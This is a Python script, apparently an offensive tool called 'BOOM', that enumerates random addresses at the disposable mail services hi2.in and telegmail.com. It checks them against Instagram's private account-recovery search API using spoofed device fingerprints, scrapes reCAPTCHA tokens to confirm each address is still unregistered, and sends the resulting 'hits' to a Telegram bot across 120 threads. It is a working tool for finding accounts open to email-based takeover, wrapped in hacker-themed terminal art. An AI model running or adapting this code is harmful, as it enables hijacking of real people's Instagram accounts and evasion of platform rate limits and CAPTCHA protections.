#hehe
# ══════════════════════════════════
#  Owner : @Sniipcy
# ═════════════════════════════════════════════════════════════════

import sys
import os
import time
import random
import json
import re
import requests
import threading
import uuid
import secrets
import base64
import shutil
import unicodedata
from threading import Lock, local
from datetime import datetime
from requests.adapters import HTTPAdapter

# ═════════════════════════════════════════════════════════════════
#  💀 CYBER HACKER THEME — BLOOD MOON EDITION 💀
# ═════════════════════════════════════════════════════════════════
BLOOD    = '\x1b[38;5;196m'   # primary red
CRIMSON  = '\x1b[38;5;160m'   # deep crimson
MAGENTA  = '\x1b[38;5;201m'   # electric magenta
PURPLE   = '\x1b[38;5;99m'    # dark purple
VIOLET   = '\x1b[38;5;129m'   # violet
CYAN     = '\x1b[38;5;51m'    # electric cyan
LIME     = '\x1b[38;5;118m'   # acid green
GOLD     = '\x1b[38;5;220m'   # gold
ORANGE   = '\x1b[38;5;214m'   # orange
WHITE    = '\x1b[38;5;255m'   # pure white
GRAY     = '\x1b[38;5;240m'   # dim gray
PINK     = '\x1b[38;5;213m'
BLUE     = '\x1b[38;5;39m'
RESET    = '\x1b[0m'
BOLD     = '\x1b[1m'

# Aliases for engine compatibility
DIM      = GRAY
GREEN    = LIME
RED      = BLOOD
YELLOW   = GOLD

THREADS      = 120
req_timeout  = 10
pool_size    = 40
thread_local = local()

# Rotating-square spinner (1-wide, safe in any terminal)
SPINNER_FRAMES = ['◢', '◣', '◤', '◥']
RAINBOW = [BLOOD, CRIMSON, MAGENTA, PURPLE, VIOLET, CYAN, LIME, GOLD, ORANGE]
STAR_COLORS = [BLOOD, CRIMSON, MAGENTA, PURPLE, CYAN, LIME, GOLD, ORANGE]
STAR_GLYPHS = ['◆', '◇', '◈', '◉', '◎', '●', '○', '▲']

OWNER = "@Sniipcy "
TAG   = "@Snipcyhu"

# ═════════════════════════════════════════════════════════════════
#  VISIBLE-WIDTH HELPER (emoji + ANSI aware)
# ═════════════════════════════════════════════════════════════════
_ANSI_RE = re.compile(r'\x1b\[[0-9;?]*[A-Za-z]')

def vw(s):
    """Approximate terminal visible width — strips ANSI, counts wide/emoji as 2."""
    clean = _ANSI_RE.sub('', s)
    w = 0
    for ch in clean:
        o = ord(ch)
        if o in (0x200B, 0x200C, 0x200D, 0xFE0E, 0xFE0F):
            continue
        if (0x1F000 <= o <= 0x1FAFF) or (0x2600 <= o <= 0x27BF) or (0x2B00 <= o <= 0x2BFF):
            w += 2
        else:
            w += 1
    return w

# ═════════════════════════════════════════════════════════════════
#  TERMINAL SIZE AUTO-DETECT
# ═════════════════════════════════════════════════════════════════
def get_term_size():
    try:
        cols, rows = shutil.get_terminal_size((40, 20))
    except:
        cols, rows = 40, 20
    if cols < 20: cols = 40
    if rows < 10: rows = 20
    return cols, rows

# ═════════════════════════════════════════════════════════════════
#  SLIM GLYPHS
# ═════════════════════════════════════════════════════════════════
SLIM_LETTERS = {
    'Y': ["█ █", " █ ", " █ "],
    '6': ["███", "█ █", "███"],
    'S': ["███", "█  ", "███"],
    'H': ["█ █", "███", "█ █"],
    'E': ["███", "██ ", "███"],
    'R': ["██ ", "█ █", "██ "],
    'A': [" █ ", "█ █", "███"],
    'N': ["█ █", "███", "█ █"],
    'V': ["█ █", "█ █", " █ "],
    'D': ["██ ", "█ █", "██ "],
    'I': ["███", " █ ", "███"],
    ' ': ["  ", "  ", "  "],
}

def render_slim(word):
    rows = ["", "", ""]
    for ch in word:
        glyph = SLIM_LETTERS.get(ch.upper(), SLIM_LETTERS[' '])
        for i in range(3):
            rows[i] += glyph[i] + " "
    return rows

def intro_animation():
    cols, rows = get_term_size()
    for shift in range(36):
        sys.stdout.write('\x1b[H\x1b[J')
        v_pad = max(0, (rows - 10) // 2)
        for _ in range(v_pad): print()
        for r in range(8):
            line = ""
            for c in range(cols - 1):
                v = (c + shift * 2 + r * 3) % 12
                if v < 2:   ch = "█"
                elif v < 4: ch = "▓"
                elif v < 6: ch = "▒"
                else:       ch = "░"
                color = RAINBOW[(c * 2 + shift + r) % len(RAINBOW)]
                line += f"{color}{ch}{RESET}"
            print(line)
        print("\n")
        msg = "💀  I N I T I A L I Z I N G   H A D I   C O R E  💀"
        pad = max(0, (cols - vw(msg)) // 2)
        print(" " * pad + f"{MAGENTA}{BOLD}{msg}{RESET}")
        sys.stdout.flush()
        time.sleep(0.028)

def show_brand_never_die():
    cols, _ = get_term_size()
    w1 = render_slim("BOOM")
    w2 = render_slim("GODDESS ")
    width = max(len(l) for l in w1 + w2)
    lines = [l.center(width) for l in w1]
    lines.append("")
    lines.extend([l.center(width) for l in w2])

    for cycle in range(4):
        sys.stdout.write('\x1b[H\x1b[J')
        print("\n" * 4)
        for r_idx, line in enumerate(lines):
            colored = ""
            for i, ch in enumerate(line):
                if ch == ' ':
                    colored += ' '
                else:
                    if (i + cycle) % 9 == 0:
                        colored += f"{BOLD}{WHITE}{ch}{RESET}"
                    else:
                        color = RAINBOW[(i + cycle * 3 + r_idx) % len(RAINBOW)]
                        colored += f"{color}{BOLD}{ch}{RESET}"
            pad = max(0, (cols - len(line)) // 2)
            print(" " * pad + colored)
        bottom = "✦ 𝑩𝑶𝑶𝑴 𝑬𝑵𝑮𝑰𝑵𝑬 ✦"
        bot_pad = max(0, (cols - vw(bottom)) // 2)
        print("\n\n" + " " * bot_pad + f"{BLOOD}{BOLD}{bottom}{RESET}")
        sys.stdout.flush()
        time.sleep(0.42)

ASCII_BIG = {
    'Y': ["██╗   ██╗", "╚██╗ ██╔╝", " ╚████╔╝ ", "  ╚██╔╝  ", "   ╚═╝   "],
    '6': [" ██████╗ ", "██╔════╝ ", "██████╗  ", "██╔═══██╗", "╚██████╔╝"],
    'S': [" ███████╗", "██╔═════╝", "╚██████╗ ", " ╚════██║", "███████╔╝"],
    'H': ["██╗   ██╗", "██║   ██║", "████████╗", "██╔═══██║", "██║   ██║"],
    'E': ["████████╗", "██╔═════╝", "██████╗  ", "██╔═══╝  ", "████████╗"],
    'R': ["██████╗  ", "██╔══██╗ ", "██████╔╝ ", "██╔══██╗ ", "██║  ╚═╝ "],
    'A': [" █████╗  ", "██╔══██╗ ", "███████║ ", "██╔══██║ ", "██║  ╚═╝ "],
    'D': ["██████╗  ", "██╔══██╗ ", "██║  ██║ ", "██║  ██║ ", "██████╔╝ "],
    'I': ["███████╗ ", "╚══██╔══╝", "   ██║   ", "   ██║   ", "███████╗ "],
}

def render_big(word):
    rows = ["", "", "", "", ""]
    for ch in word:
        glyph = ASCII_BIG.get(ch.upper(), ["         ", "         ", "         ", "         ", "         "])
        for i in range(5):
            rows[i] += glyph[i] + " "
    return rows

WORD_NAME = render_big("BOOM")
NAME_WIDTH = max(len(l) for l in WORD_NAME)

def colorize_word(text, offset=0, hl=None, hl_rng=3):
    out = []
    for i, ch in enumerate(text):
        if ch == ' ':
            out.append(ch)
        elif hl is not None and abs(i - hl) <= hl_rng:
            out.append(f"{BOLD}{WHITE}{ch}{RESET}")
        else:
            out.append(f"{RAINBOW[(i + offset) % len(RAINBOW)]}{ch}")
    out.append(RESET)
    return ''.join(out)

def build_star_row(count, offset=0, frame=0):
    stars = []
    for i in range(count):
        idx = (i * 3 + offset + frame) % len(STAR_COLORS)
        m = (i + frame) % len(STAR_GLYPHS)
        ch = STAR_GLYPHS[m]
        if random.random() < 0.10:
            stars.append(f"{BOLD}{WHITE}{ch}{RESET} ")
        else:
            stars.append(f"{STAR_COLORS[idx]}{ch}{RESET} ")
    return ''.join(stars)

def banner_geometry(cols):
    side = max(0, (cols - NAME_WIDTH - 4) // 4)
    width = side * 4 + NAME_WIDTH + 2
    return side, width

def build_banner_lines(cols, offset=0, frame=0, hl=None, glitch_rows=()):
    side, _ = banner_geometry(cols)
    lines = []
    for r in range(5):
        left = build_star_row(side, offset, frame)
        right = build_star_row(side, offset + 7, frame + 3)
        word = WORD_NAME[r]
        if r in glitch_rows:
            word = (" " + word[:-1]) if frame % 2 == 0 else (word[1:] + " ")
        lines.append(f"{BLOOD}│{RESET}{left}{colorize_word(word, offset + r * 3, hl)}{right}{BLOOD}│{RESET}")
    return lines

def print_owner_tag():
    cols, _ = get_term_size()
    tag = (f"{BLOOD}💀{RESET} {WHITE}{BOLD}BOOM{RESET} {BLOOD}💀{RESET}"
           f"   {GRAY}▸{RESET} {MAGENTA}{BOLD}{OWNER}{RESET}")
    pad = max(0, (cols - vw(tag)) // 2)
    print(" " * pad + tag)
    print()

def animate_banner_fast(cycles=2):
    cols, _ = get_term_size()
    side, width = banner_geometry(cols)
    border = f"{BLOOD}{'═' * width}{RESET}"

    sys.stdout.write('\x1b[H\x1b[J\x1b[?25l')
    sys.stdout.write("\n" + border + "\n")
    for _ in range(5):
        sys.stdout.write("\n")
    sys.stdout.write(border + "\n")
    sys.stdout.flush()

    row0 = 3
    total = 28
    for _ in range(cycles):
        for f in range(total):
            hl = int((f / total) * (NAME_WIDTH + 8)) - 4
            glitch = (0, 2) if f % 7 == 0 else ()
            rows = build_banner_lines(cols, f * 2, f // 2, hl, glitch)
            for i, ln in enumerate(rows):
                sys.stdout.write(f"\x1b[{row0 + i};1H{ln}\x1b[K")
            sys.stdout.flush()
            time.sleep(0.032)

    static = build_banner_lines(cols, 0, 0, None, ())
    for i, ln in enumerate(static):
        sys.stdout.write(f"\x1b[{row0 + i};1H{ln}\x1b[K")
    sys.stdout.write(f"\x1b[{row0 + 5};1H\x1b[?25h")
    sys.stdout.flush()

def draw_banner_static():
    cols, _ = get_term_size()
    _, width = banner_geometry(cols)
    border = f"{BLOOD}{'═' * width}{RESET}"
    print()
    print(border)
    for row in build_banner_lines(cols, 0, 0, None, ()):
        print(row)
    print(border)
    print()

def print_sub_banner():
    print(f"{MAGENTA}          ◢◤  BOOM ENGINE GARAM HO RHI HAI 💋  ◥◣{RESET}")
    print()
    print(f"{GRAY}     ──────────────────────────────────────────────────{RESET}")
    print(f"{WHITE}        {MAGENTA}🎯 PLATFORM{RESET} : {WHITE}hi2.in & telegmail.com{RESET}")
    print(f"{WHITE}        {MAGENTA}💀 HACKER  {RESET} : {LIME}{BOLD}@Sniipcy {RESET}")
    print(f"{WHITE}        {MAGENTA}⚡ STATUS  {RESET} : {LIME}100% Fully Loaded{RESET}")
    print(f"{GRAY}     ──────────────────────────────────────────────────{RESET}")
    print()
    print(f"{BLOOD}  ⚡ ───────────  [ 💀 READY TO HARVEST HITS 💀 ]  ─────────── ⚡{RESET}")
    print()

def loading_bar(label, duration=1.0, width=32):
    steps = 40
    step_time = duration / steps
    for i in range(steps + 1):
        filled = int(width * i / steps)
        bar = ""
        for c in range(width):
            if c < filled:
                if abs(c - filled) < 3:
                    bar += f"{BOLD}{WHITE}█{RESET}"
                else:
                    bar += f"{LIME}█{RESET}"
            else:
                bar += f"{GRAY}░{RESET}"
        pct = int(100 * i / steps)
        spin = SPINNER_FRAMES[i % len(SPINNER_FRAMES)]
        sys.stdout.write(
            f"\r  {BLOOD}💀{RESET} {CYAN}{spin}{RESET}  {WHITE}{label:<28}{RESET} "
            f"{GOLD}⟨{RESET}{bar}{GOLD}⟩{RESET} "
            f"{CYAN}{pct:3d}%{RESET}\x1b[K"
        )
        sys.stdout.flush()
        time.sleep(step_time)
    sys.stdout.write('\n')
    sys.stdout.flush()

# ═════════════════════════════════════════════════════════════════
#  STARTUP SEQUENCE
# ═════════════════════════════════════════════════════════════════
intro_animation()
show_brand_never_die()
animate_banner_fast(cycles=2)
print_owner_tag()
print_sub_banner()

print(f"{MAGENTA}  ┌──────────────────────────────────────────────────────┐{RESET}")
print(f"{MAGENTA}  │{RESET}  {WHITE}💀 ENTER YOUR TELEGRAM CREDENTIALS                  {MAGENTA}│{RESET}")
print(f"{MAGENTA}  └──────────────────────────────────────────────────────┘{RESET}")
print()

chat_id   = input(f"  {MAGENTA}▸{RESET} {WHITE}Telegram Chat ID   :{RESET} ").strip()
print("")
bot_token = input(f"  {MAGENTA}▸{RESET} {WHITE}Telegram Bot Token :{RESET} ").strip()
print("")

loading_bar("Initializing high-speed core", duration=0.4)
loading_bar("Synchronizing worker threads", duration=0.3)

sys.stdout.write('\x1b[H\x1b[J')
print()
draw_banner_static()
print_owner_tag()
print_sub_banner()

def print_status_header():
    line_content = (f" {LIME}💀 ONLINE{RESET} {GRAY}│{RESET} "
                    f"{CYAN}⚡ {WHITE}{THREADS}{RESET} threads {GRAY}│{RESET} "
                    f"{CYAN}🔥 {WHITE}Fast Engine{RESET} {GRAY}│{RESET} "
                    f"{CYAN}🎯 hi2.in+telegmail{RESET} ")
    cw = vw(" 💀 ONLINE │ ⚡ 120 threads │ 🔥 Fast Engine │ 🎯 hi2.in+telegmail ")
    border = '═' * cw
    print(f"{BLOOD}  ╔{border}╗{RESET}")
    print(f"{BLOOD}  ║{RESET}{line_content}{BLOOD}║{RESET}")
    print(f"{BLOOD}  ╚{border}╝{RESET}")
    print()

print_status_header()

# ═════════════════════════════════════════════════════════════════
#  CORE ENGINE  (logic untouched — only UI rewritten)
# ═════════════════════════════════════════════════════════════════
start_time  = time.time()
hits  = 0
goods = 0
taken = 0
bad   = 0
_display_lock = Lock()
_file_lock    = Lock()

def display():
    with _display_lock:
        uptime = int(time.time() - start_time)
        h, m, s = uptime // 3600, (uptime % 3600) // 60, uptime % 60
        spin = SPINNER_FRAMES[uptime % len(SPINNER_FRAMES)]
        hit_pulse = LIME if hits > 0 else GRAY
        stats = (
            f"\r  💀 {WHITE}[BOOM]{RESET} {BLOOD}{spin}{RESET} "
            f"{GRAY}│{RESET} {LIME}HITS {hit_pulse}{BOLD}{hits:>4}{RESET} "
            f"{GRAY}│{RESET} {CYAN}GOOD {goods:>4}{RESET} "
            f"{GRAY}│{RESET} {MAGENTA}TAKEN {taken:>4}{RESET} "
            f"{GRAY}│{RESET} {BLOOD}BAD {bad:>4}{RESET} "
            f"{GRAY}│{RESET} {WHITE}{h:02d}:{m:02d}:{s:02d}{RESET}   \x1b[K"
        )
        sys.stdout.write(stats)
        sys.stdout.flush()

def live_display_loop():
    while True:
        display()
        time.sleep(0.5)

class ReportManager:
    def __init__(self, token, chat_id):
        self.token = token
        self.chat_id = chat_id
        self._working = True

    def _send_retry(self, msg, retries=3, delay=1):
        url = f"https://api.telegram.org/bot{self.token}/sendMessage"
        payload = {"chat_id": self.chat_id, "text": msg, "parse_mode": "HTML"}
        for _ in range(retries):
            try:
                r = requests.post(url, json=payload, timeout=8)
                if r.status_code == 200:
                    return True
                time.sleep(delay)
            except Exception:
                time.sleep(delay)
        return False

    def send(self, msg):
        if not self._working:
            return False
        if not self._send_retry(msg):
            self._working = False
            return False
        return True

    def save_file(self, msg, filename='BOOM_hits.txt'):
        with _file_lock:
            with open(filename, 'a', encoding='utf-8') as f:
                f.write(f'{msg}\n')

    @staticmethod
    def _esc(s):
        return str(s).replace('&', '&amp;').replace('<', '&lt;').replace('>', '&gt;')

    def format_hit(self, email):
        e = self._esc
        user   = email.split('@')[0]
        domain = email.split('@')[1]

        W = 60

        def box_line(content, visible_len=None):
            if visible_len is None:
                visible_len = vw(content)
            pad = W - 2 - visible_len
            if pad < 0: pad = 0
            return f"{BLOOD}  ║{RESET}  {content}{' ' * pad}{BLOOD}║{RESET}"

        def row(label, value, vcolor=WHITE):
            content = f"{WHITE}{label:<11}{RESET}: {vcolor}{value}{RESET}"
            return box_line(content)

        title_txt = "❤️BOOM SENT A HIT❤️"
        title = f"{LIME}{BOLD}{title_txt}{RESET}"
        title_line = box_line(title, vw(title_txt))

        console_lines = [
            "",
            f"{BLOOD}  ╔{'═' * W}╗{RESET}",
            title_line,
            f"{BLOOD}  ╠{'═' * W}╣{RESET}",
            row("EMAIL",    f"📧 {email}",        LIME),
            row("USERNAME", f"👤 {user}",         CYAN),
            row("DOMAIN",   f"🌐 @{domain}",       CYAN),
            f"{BLOOD}  ╠{'═' * W}╣{RESET}",
            row("IG STATUS",  "✅ Found (Exists)",        LIME),
            row("AVAILABLE",  "✅ Available (Not Taken)", LIME),
            f"{BLOOD}  ╠{'═' * W}╣{RESET}",
            row("ENGINE",  "⚡ Hi2 & Telegmail Engine", WHITE),
            f"{BLOOD}  ╚{'═' * W}╝{RESET}",
            "",
        ]
        console_msg = '\n'.join(console_lines)

        tg_lines = [
            "╔═══════════════════════════════╗",
            "  ❤️ <b>BOOM SENT A HIT ❤️</b>",
            "╚═══════════════════════════════╝",
            "",
            f"📧 <b>Email</b>      : <code>{e(email)}</code>",
            f"👤 <b>Username</b>   : <b>{e(user)}</b>",
            f"🌐 <b>Domain</b>     : @{e(domain)}",
            "",
            "━━━━━━━━━━━━━━━━━━━━━━━━━━",
            "💀 <b>IG Status</b>  : ✅ Found (Exists)",
            "💀 <b>Available</b>  : ✅ Available (Not Taken)",
            "━━━━━━━━━━━━━━━━━━━━━━━━━━",
            f"🔗 <b>Owner</b>      : @Sniipcy ",
        ]
        return console_msg, '\n'.join(tg_lines)

reporter = ReportManager(bot_token, chat_id)

BLOKS_VERSION = "5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b"
IG_URL = "https://i.instagram.com/api/v1/bloks/async_action/com.bloks.www.caa.ar.search.async/"
IG_FIELDS = ('"user_id"','"pk"','"username"','"full_name"',
             '"profile_pic_url"','"is_private"','"is_verified"',
             '"follower_count"','"account_type"')
BK_CONTEXT       = json.dumps({"bloks_version": BLOKS_VERSION, "styles_id": "instagram"})
IG_APP_ID        = '567067343352427'
IG_FRIENDLY_NAME = 'IgApi: bloks/async_action/com.bloks.www.caa.ar.search.async/'
IG_LOCALE        = 'en_IN'
IG_ACCEPT_LANG   = 'en-IN, en-US'
EXP_GROUP        = 'caa_iteration_v3_perf_ig_4'
FLOW_VERSION     = 'pre_mt_behavior'
LOGIN_HOME       = 'login_home'
LOGGED_OUT       = 'logged_out'
SEARCH_TYPE      = 'email_or_username'
BUILD_TYPE       = 'release'
QPL_MARKER_ID    = 36707139

RC_SITEKEY     = "6LfEUPkgAAAAAKTgbMoewQkWBEQhO2VPL4QviKct"
RC_CO          = "aHR0cHM6Ly9oaTIuaW46NDQz"
RC_VERSION     = "XrIDux0s7SoNe6_IHkjGC92W"
RC_ANCHOR_URL  = "https://www.google.com/recaptcha/api2/anchor?ar=1"
RC_ENT_ANCHOR  = "https://www.google.com/recaptcha/enterprise/anchor?"
RC_RELOAD_URL  = "https://www.google.com/recaptcha/enterprise/reload"
HI2_API        = "https://hi2.in/api/custom"
USER_AGENT     = "Mozilla/5.0"
AUTH_HEADER    = "Basic bnVsbA=="
ACCEPT_HDR     = "application/json, text/plain, */*"
ALREADY_TAKEN  = "already taken"
RC_TOKEN_SPLIT = "recaptcha-token\" value=\""
RC_RESP_SPLIT  = "resp\",\""

BRANDS = ["samsung", "Google", "Xiaomi", "OnePlus", "Nothing", "OPPO", "vivo", "realme", "motorola", "Apple"]
MODELS = ["SM-G973F", "Pixel 7", "M2102J20SG", "ONEPLUS A6003", "SM-S901B", "iPhone 13", "iPhone 14", "iPhone 15"]
DPIS = ["320", "420", "480", "640"]
RESOLUTIONS = ["720x1280", "1080x1920", "1080x2340", "1080x2400"]
ANDROID_VERS = ["11", "12", "13", "14"]
IG_VERS      = [300, 310, 320, 330, 340]
TZ_OFFSETS   = [0, 120, 180, 240, 300, 330, 360, 420, 480]

EMAIL_CHARS = 'abcdefghijklmnopqrstuvwxyz'
NAME_MIN    = 5
NAME_MAX    = 6
DOMAINS     = ["@hi2.in", "@telegmail.com"]

def get_session(proxy=None):
    key = proxy or "_noproxy_"
    store = getattr(thread_local, "sessions", None)
    if store is None:
        store = {}
        thread_local.sessions = store
    s = store.get(key)
    if s is None:
        s = requests.Session()
        adapter = HTTPAdapter(pool_connections=pool_size, pool_maxsize=pool_size,
                              max_retries=0, pool_block=False)
        s.mount("https://", adapter)
        s.mount("http://", adapter)
        s.headers.update({"Connection": "keep-alive"})
        store[key] = s
    return s

def solve_recaptcha():
    try:
        anchor = f"{RC_ANCHOR_URL}&k={RC_SITEKEY}&co={RC_CO}&hl=en&v={RC_VERSION}&size=invisible"
        params = anchor.split('?')[1]
        r = requests.get(f'{RC_ENT_ANCHOR}{params}', timeout=6)
        tok = r.text.split(RC_TOKEN_SPLIT)[1].split('"')[0]
        payload = f"v={RC_VERSION}&reason=q&c={tok}&k={RC_SITEKEY}&co={RC_CO}&hl=en&size=invisible"
        hdrs = {
            "User-Agent": USER_AGENT,
            "Referer": f"{RC_ENT_ANCHOR}{params}",
            "Content-Type": "application/x-www-form-urlencoded"
        }
        resp = requests.post(RC_RELOAD_URL, data=payload, headers=hdrs, timeout=6)
        return resp.text.split(RC_RESP_SPLIT)[1].split('"')[0]
    except Exception:
        return None

def hi2_is_taken(email):
    if "@" not in email:
        return None
    dom = email.split("@")[1]
    pfx = email.split("@")[0]
    solve = solve_recaptcha()
    if not solve:
        return None
    data = {'domain': dom, 'prefix': pfx, 'recaptcha': solve}
    hdrs = {
        'User-Agent': USER_AGENT,
        'Accept': ACCEPT_HDR,
        'authorization': AUTH_HEADER,
    }
    try:
        r = requests.post(HI2_API, data=data, headers=hdrs, timeout=8)
        res = r.json()
        if ALREADY_TAKEN in str(res):
            return True
        return False
    except Exception:
        return None

def ig_lookup(email):
    dev = str(uuid.uuid4())
    fam = str(uuid.uuid4())
    aid = "android-" + secrets.token_hex(8)
    brd = random.choice(BRANDS)
    mdl = random.choice(MODELS)
    dpi = random.choice(DPIS)
    res = random.choice(RESOLUTIONS)
    av  = random.choice(ANDROID_VERS)
    igv = random.choice(IG_VERS)
    tz  = str(random.choice(TZ_OFFSETS))
    ua  = f"Instagram {igv}.0.0.{random.randint(10,99)} Android ({av}; {dpi}dpi; {res}; {brd}; {mdl}; en_US)"

    inner = {
        "aac": json.dumps({
            "aac_init_timestamp": int(time.time()),
            "aacjid": str(uuid.uuid4()),
            "aaccs": secrets.token_urlsafe(32)
        }),
        "flash_call_permissions_status": {
            "READ_PHONE_STATE": "PERMANENTLY_DENIED",
            "READ_CALL_LOG": "DENIED",
            "ANSWER_PHONE_CALLS": "DENIED"
        },
        "was_headers_prefill_available": 0,
        "network_bssid": None,
        "sfdid": "",
        "fetched_email_token_list": {},
        "search_query": email,
        "auth_secure_device_id": "",
        "ig_oauth_token": [],
        "cloud_trust_token": None,
        "was_headers_prefill_used": 0,
        "sso_accounts_auth_data": [],
        "encrypted_msisdn": "",
        "device_network_info": None,
        "text_input_id": f"akyuf0:{random.randint(50, 70)}",
        "zero_balance_state": None,
        "android_build_type": BUILD_TYPE,
        "accounts_list": [],
        "is_oauth_without_permission": 0,
        "ig_android_qe_device_id": dev,
        "gms_incoming_call_retriever_eligibility": "client_not_supported",
        "search_screen_type": SEARCH_TYPE,
        "is_whatsapp_installed": 1,
        "lois_settings": {"lois_token": ""},
        "ig_vetted_device_nonce": None,
        "headers_infra_flow_id": "",
        "fetched_email_list": []
    }

    outer = {
        "event_request_id": str(uuid.uuid4()),
        "is_from_logged_out": 0,
        "layered_homepage_experiment_group": None,
        "device_id": aid,
        "login_surface": LOGIN_HOME,
        "waterfall_id": str(uuid.uuid4()),
        "INTERNAL__latency_qpl_instance_id": random.uniform(6.3e13, 6.5e13),
        "is_platform_login": 0,
        "context_data": "",
        "login_entry_point": LOGGED_OUT,
        "INTERNAL__latency_qpl_marker_id": QPL_MARKER_ID,
        "family_device_id": fam,
        "offline_experiment_group": EXP_GROUP,
        "access_flow_version": FLOW_VERSION,
        "is_from_logged_in_switcher": 0,
        "qe_device_id": dev
    }

    payload = {
        'params': json.dumps({"client_input_params": inner, "server_params": outer}),
        'bk_client_context': BK_CONTEXT,
        'bloks_versioning_id': BLOKS_VERSION
    }

    hdrs = {
        'User-Agent': ua,
        'accept-language': IG_ACCEPT_LANG,
        'x-bloks-version-id': BLOKS_VERSION,
        'x-fb-friendly-name': IG_FRIENDLY_NAME,
        'x-ig-android-id': aid,
        'x-ig-app-id': IG_APP_ID,
        'x-ig-app-locale': IG_LOCALE,
        'x-ig-device-id': dev,
        'x-ig-family-device-id': fam,
        'x-ig-timezone-offset': tz,
        'x-mid': base64.urlsafe_b64encode(secrets.token_bytes(18)).decode().rstrip('='),
        'x-pigeon-rawclienttime': str(time.time()),
        'x-pigeon-session-id': f'UFS-{uuid.uuid4()}-0',
        'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8'
    }

    try:
        r = get_session().post(IG_URL, data=payload, headers=hdrs, timeout=req_timeout)
        code = r.status_code
        if code == 429:
            return (False, 'rate')
        if code in (403, 400):
            tl = r.text.lower()
            if 'checkpoint' in tl or 'rate' in tl:
                return (False, 'rate')
            return (False, 'bad')
        if code != 200:
            return (False, 'bad')

        text = r.text
        low  = text.lower()

        if 'checkpoint_required' in low or 'please wait' in low:
            return (False, 'rate')

        hp = any(k in low for k in IG_FIELDS)
        hq = email.lower() in low

        if hp and hq:
            return (True, 'hit')
        if hq and len(text) > 2000:
            return (True, 'hit')
        return (False, 'bad')
    except Exception:
        return (False, 'err')

def gen_email(dom):
    n = random.randint(NAME_MIN, NAME_MAX)
    return ''.join(random.choices(EMAIL_CHARS, k=n)) + dom

def worker():
    global hits, goods, taken, bad
    while True:
        try:
            email = gen_email(random.choice(DOMAINS))
            ok, st = ig_lookup(email)

            if ok:
                goods += 1
                hi2_taken = None
                try:
                    hi2_taken = hi2_is_taken(email)
                except Exception:
                    hi2_taken = None

                if hi2_taken is False:
                    hits += 1
                    console_msg, tg_msg = reporter.format_hit(email)
                    sys.stdout.write('\r' + ' ' * 140 + '\r')
                    print(console_msg)
                    plain = re.sub(r'<[^>]+>', '', tg_msg)
                    reporter.save_file(plain)
                    reporter.send(tg_msg)
                else:
                    taken += 1
            else:
                bad += 1
                if st == 'rate':
                    time.sleep(0.01)
                elif st == 'err':
                    time.sleep(0.005)
        except Exception:
            time.sleep(0.02)

def main():
    threading.Thread(target=live_display_loop, daemon=True).start()
    for _ in range(THREADS):
        threading.Thread(target=worker, daemon=True).start()
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        sys.stdout.write('\x1b[?25h')
        sys.stdout.flush()
        print('\n')
        end_content = f"   {MAGENTA}{BOLD}💀 BOOM HI2 ENGINE — ENDED 💀{RESET}"
        end_cw = vw("   💀 BOOM HI2 ENGINE — ENDED 💀")
        border = '═' * end_cw
        print(f"{BLOOD}  ╔{border}╗{RESET}")
        print(f"{BLOOD}  ║{RESET}{end_content}{BLOOD}║{RESET}")
        print(f"{BLOOD}  ╚{border}╝{RESET}")
        print(f"{GRAY}        💀 owner {RESET}{MAGENTA}{BOLD}{OWNER}{RESET} {GRAY}• BOOM TURBO{RESET}")
        print()

if __name__ == "__main__":
    main()